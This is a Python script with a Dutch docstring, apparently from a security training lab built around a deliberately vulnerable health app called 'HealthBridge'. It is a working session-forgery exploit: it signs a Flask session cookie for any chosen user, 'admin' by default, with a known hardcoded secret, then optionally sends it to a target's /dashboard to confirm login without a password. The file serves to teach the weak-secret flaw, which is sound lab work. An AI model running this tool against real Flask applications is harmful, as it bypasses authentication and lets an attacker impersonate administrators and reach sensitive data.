#!/usr/bin/env python3
"""
session_demo.py — Flask session forgery via hardcoded secret (HealthBridge-lab)
==============================================================================
De app gebruikt een hardcoded, zwak session secret ('healthbridge2024',
OWASP A02 / CWE-798). Flask-sessies zijn slechts HMAC-gesigneerde cookies:
wie het secret kent, kan een geldige cookie voor ELKE gebruiker signeren —
dus ook voor 'admin' — zonder ooit een wachtwoord te kennen.

Gebruik:
  python session_demo.py --secret healthbridge2024 --user admin
  # gebruik de cookie meteen op de Azure-lab-app:
  python session_demo.py --secret healthbridge2024 --user admin --url https://healthbridge-lab-app.azurewebsites.net
  # of lokaal:
  python session_demo.py --secret healthbridge2024 --user admin --url http://localhost:8080

Zonder --url: print alleen de geforgede cookie (plak die in DevTools -> Cookies).
Met --url: gebruikt de cookie meteen om /dashboard te openen en toont als wie.

Gelijkwaardig met:  flask-unsign --sign --secret 'healthbridge2024' --cookie "{'user':'admin'}"

Alleen voor de eigen, geautoriseerde HealthBridge-labomgeving.
"""
import argparse
import sys

from flask import Flask
from flask.sessions import SecureCookieSessionInterface

C_G = "\033[92m"; C_Y = "\033[93m"; C_C = "\033[96m"; C_R = "\033[91m"; C_D = "\033[2m"; C_X = "\033[0m"


def forge(secret, payload):
    app = Flask(__name__)
    app.secret_key = secret
    s = SecureCookieSessionInterface().get_signing_serializer(app)
    return s.dumps(payload)


def main():
    ap = argparse.ArgumentParser(description="Flask session forgery")
    ap.add_argument("--secret", default="healthbridge2024")
    ap.add_argument("--user", default="admin", help="gebruiker om als te verschijnen")
    ap.add_argument("--url", help="optioneel: gebruik de cookie meteen op deze app")
    a = ap.parse_args()

    cookie = forge(a.secret, {"user": a.user})
    print(f"\n{C_C}=== Flask session forgery ==={C_X}")
    print(f"{C_C}[1]{C_X} Secret : {C_D}{a.secret}{C_X}")
    print(f"{C_C}[2]{C_X} Payload: {{'user': '{a.user}'}}")
    print(f"{C_G}[3]{C_X} Geforgede cookie:")
    print(f"    session={C_Y}{cookie}{C_X}")

    if not a.url:
        print(f"\n    Plak deze in DevTools -> Application -> Cookies en refresh.")
        return 0

    import requests
    s = requests.Session()
    s.cookies.set("session", cookie)
    r = s.get(f"{a.url.rstrip('/')}/dashboard", allow_redirects=False, timeout=20)
    if r.status_code == 200 and "Welkom terug," in r.text:
        who = r.text.split("Welkom terug,", 1)[1].split("<", 1)[0].strip()
        print(f"\n{C_G}[4] SESSIE VERVALST — ingelogd als '{who}' zonder wachtwoord.{C_X}")
        return 0
    print(f"\n{C_R}[4] Cookie werd niet geaccepteerd (status {r.status_code}).{C_X}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
